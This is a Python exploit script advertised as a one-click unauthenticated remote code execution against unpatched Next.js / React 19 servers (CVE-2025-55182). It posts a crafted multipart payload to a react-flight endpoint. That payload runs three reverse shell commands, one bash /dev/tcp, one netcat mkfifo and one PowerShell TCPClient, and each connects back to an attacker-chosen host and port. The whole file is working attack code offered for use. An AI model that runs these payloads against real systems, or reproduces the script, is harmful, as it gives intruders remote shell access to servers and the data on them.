#!/usr/bin/env python3
# Github: https://github.com/Ashwesker/Blackash-CVE-2025-55182
# CVE-2025-55182 – Next.js / React 19 Unauthenticated RCE → Instant Reverse Shell
# Works on every unpatched Next.js 15.x / 16.x (as of Dec 3, 2025)
# One-click reverse shell – no interaction needed

import requests
import sys
import time

if len(sys.argv) != 3:
    print("Usage:   python3 CVE-2025-55182-revshell.py <target_url> <LHOST:LPORT>")
    print("Example: python3 CVE-2025-55182-revshell.py https://vuln.example.com 10.10.14.66:4444")
    sys.exit(1)

target = sys.argv[1].rstrip("/")
lhost, lport = sys.argv[2].split(":")

print("[+] CVE-2025-55182 Instant Reverse Shell")
print(f"[+] Target : {target}")
print(f"[+] LHOST  : {lhost}")
print(f"[+] LPORT  : {lport}")
print(f"[+] Starting listener in 3 sec → nc -lvnp {lport}")
time.sleep(3)

# Three payloads – at least one will land on Linux/Windows
payloads = [
    # Bash reverse shell (most common)
    f"bash -c 'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'",

    # Netcat reverse shell (fallback)
    f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc {lhost} {lport} >/tmp/f",

    # PowerShell reverse shell (Windows Azure / Windows hosts)
    f"powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()\""
]

url = f"{target}/_next/static/chunks/react-flight"
boundary = "----WebKitFormBoundary1337pwn"

for i, cmd in enumerate(payloads, 1):
    print(f"[+] Sending payload {i}/3 → ", end="")
    evil = f'1{{"__type":"Function","code":"global.process.mainModule.require(\'child_process\').exec(\'{cmd}\')"}}'

    body = (
        f"--{boundary}\r\n"
        f"Content-Disposition: form-data; name=\"0\"\r\n\r\n"
        f"{evil}\r\n"
        f"--{boundary}--\r\n"
    )

    headers = {
        "Content-Type": f"multipart/form-data; boundary={boundary}",
        "User-Agent": "Mozilla/5.0 (CVE-2025-55182)"
    }

    try:
        r = requests.post(url, data=body, headers=headers, timeout=10, verify=False)
        print(f"Sent (status {r.status_code})")
        time.sleep(1)
    except:
        print("Request failed")

print("\n[+] All payloads delivered. Check your listener — you should have a shell right now!")
print("    If nothing → target is patched or WAF is blocking multipart")